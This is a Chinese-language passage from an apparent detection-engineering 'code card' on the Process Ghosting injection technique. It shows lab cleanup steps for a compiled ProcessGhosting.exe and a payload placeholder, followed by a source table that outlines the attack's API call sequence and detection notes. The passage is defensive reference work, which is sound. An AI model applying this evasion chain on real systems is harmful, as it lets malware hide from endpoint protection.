- 手工复核与结束残留进程：若工具被强行终止，临时文件可能处于删除挂起状态，子进程可能仍在运行。按 PID 只结束本卡创建的测试子进程，例如 `taskkill /PID 1234 /F` 或 PowerShell `Stop-Process -Id 1234 -Force`（示例数字换成实际 PID），不要按映像名批量结束系统进程；在系统临时目录按 `cskf-ghost-*.tmp` 检索并用 `Remove-Item` 仅删除匹配的本卡临时文件，删除前确认非他人文件。最稳妥做法是关闭隔离虚拟机并恢复测试前快照。
- 删除测试文件与日志：删除隔离靶场中的自备 `<PAYLOAD_PE>`、编译产物 `ProcessGhosting.exe` 与 `.obj`、临时配置 `cskf.json`、重定向的 `stderr` 日志；核对工作目录与仓库中只保留本卡 Markdown，没有二进制、PE 样本、日志与脚本。
- 清理环境变量与配置：PowerShell `Remove-Item Env:CSKF_PAYLOAD_PE, Env:CSKF_LOG_LEVEL, Env:CSKF_CONFIG`（或逐个 `Remove-Item Env:CSKF_*`），Bash `unset CSKF_PAYLOAD_PE CSKF_LOG_LEVEL CSKF_CONFIG`，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测配置：若为采集事件临时调整过 Sysmon 配置，用 `sysmon64 -c` 加备份配置文件路径重新加载或恢复快照，删除采集到的 evtx 副本与临时日志，复核 Sysmon 配置与测试前一致、无本卡工具与测试子进程残留。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层配置注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-21 需求行、调用链与检测观测要求；本次只写卡文件，未改 README 与交接表。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-21 行。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md)、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)：Process Ghosting 调用链、检测映射与家族对照。
- [上游 process_ghosting/README.md](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/README.md)、[main.cpp](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/main.cpp)、[ntdll_undoc.h](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/ntdll_undoc.h)、[process_env.cpp](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/process_env.cpp)：删除挂起建节、`NtCreateProcessEx` 与 `NtCreateThreadEx` 声明、归一化进程参数构造的原文对照。
- [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)：4688 与 Sysmon 1/8/10/11/23/25/26 分工与模块化配置。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)：T1055 家族静态对照。
- [SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)：Sysmon 事件编号与字段说明。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | 标题与发布者 | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- | --- |
| Elastic Blog | What you need to know about Process Ghosting, a new executable image tampering attack（Gabriel Landau，Elastic） | <https://www.elastic.co/blog/process-ghosting-a-new-executable-image-tampering-attack> | 2021-06-15 发布，2026-12-22 核对 | 删除挂起→写 PE→`SEC_IMAGE`→关句柄→`NtCreateProcessEx`→进程参数→`NtCreateThreadEx` 时序；`FILE_DELETE_ON_CLOSE` 与 `FileDispositionInformation` 差异、`STATUS_CANNOT_DELETE`/`STATUS_DELETE_PENDING`/`STATUS_FILE_DELETED`、`PS_CREATE_NOTIFY_INFO.FileObject` 检测思路 |
| Microsoft Learn | NtSetInformationFile function（Microsoft，WDK） | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntsetinformationfile> | 文档页 2026-12-22 核对 | `FileDispositionInformation (13)`、`FileDispositionInformationEx (64)`、`DELETE` 权限要求、置位后句柄仅可 `NtClose` 的约束 |
| Microsoft Learn | FILE_DISPOSITION_INFORMATION_EX structure（Microsoft，WDK） | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/ns-ntddk-_file_disposition_information_ex> | 文档页 2026-12-22 核对 | `Flags` 取值 `FILE_DISPOSITION_DELETE (0x1)`、`POSIX_SEMANTICS (0x2)`、`FORCE_IMAGE_SECTION_CHECK (0x4)`、`ON_CLOSE (0x8)`、`IGNORE_READONLY_ATTRIBUTE (0x10)` 与 `STATUS_CANNOT_DELETE` 条件 |
| Microsoft Learn | CreateFileW / NtCreateFile（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew> | 文档页 2026-12-22 核对 | `FILE_FLAG_DELETE_ON_CLOSE` 与 `FILE_SUPERSEDE` 语义、后续按路径打开失败 |
| Microsoft Learn | Sysmon events / Sysmon（Microsoft Sysinternals） | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | v15.31（2026-12-15 页面版本） | 事件 1/7/8/10/11/23/25/26 语义与 Schema |
| MITRE ATT&CK | Process Injection, T1055；Process Hollowing, T1055.012；Process Doppelgänging, T1055.013（MITRE） | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1055/012/> ；<https://attack.mitre.org/techniques/T1055/013/> | v20（2026-12-22 核对） | T1055 子技术清单（无 Process Ghosting 专属编号）、战术 Stealth/TA0005 与 Privilege Escalation/TA0004、AN1501/DET0544 检测方向 |
| hasherezade（库内上游原文） | Process Ghosting README 与源码（hasherezade） | <https://github.com/hasherezade/process_ghosting> | 库内原文目录 `上游原文/process_ghosting`，2026-12-22 核对 | 32 位仅支持 32 位系统、`MEM_IMAGE` 未命名、`GetProcessImageFileName` 返回空串、归一化参数原地址复制 |

未在官方文档中取得稳定结论或未在本机实测的事项：`FileDispositionInformationEx` 在不同 Windows 10/11 build 上的可用起始版本与扩展标志行为、`FILE_DISPOSITION_POSIX_SEMANTICS` 对删除挂起可见性的具体影响、非 NTFS 卷上的删除挂起结果、不同 build 下 `PS_CREATE_NOTIFY_INFO` 的 `ImageFileName`/`CommandLine`/`FileObject` 填充、Sysmon 1/7/8/10/23/25/26 在本调用链上的实际触发与字段枚举、ETW-TI 与 EDR 规则命中阈值、进程参数归一化布局在不同版本 `ntdll` 上的差异、VBS/HVCI 或 ASR 策略下的拦截表现，均留待隔离靶场回填；本卡证据状态为「文档核对」，不写成靶场实测。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、Windows SDK/MSVC 版本号、MITRE ATT&CK 编号与 URL、Elastic 文章标题与地址归各自发布方所有，仅作出处标注与事实核对；第三方文档与上游源码的完整内容与使用条款以对应 URL 与库内原文目录中的许可文件为准。文中不包含真实地址、令牌、凭据、密钥、主机名与真实恶意 PE，示例路径、PID、基址与日志时间戳均为虚构。

取得日期：2026-12-22。
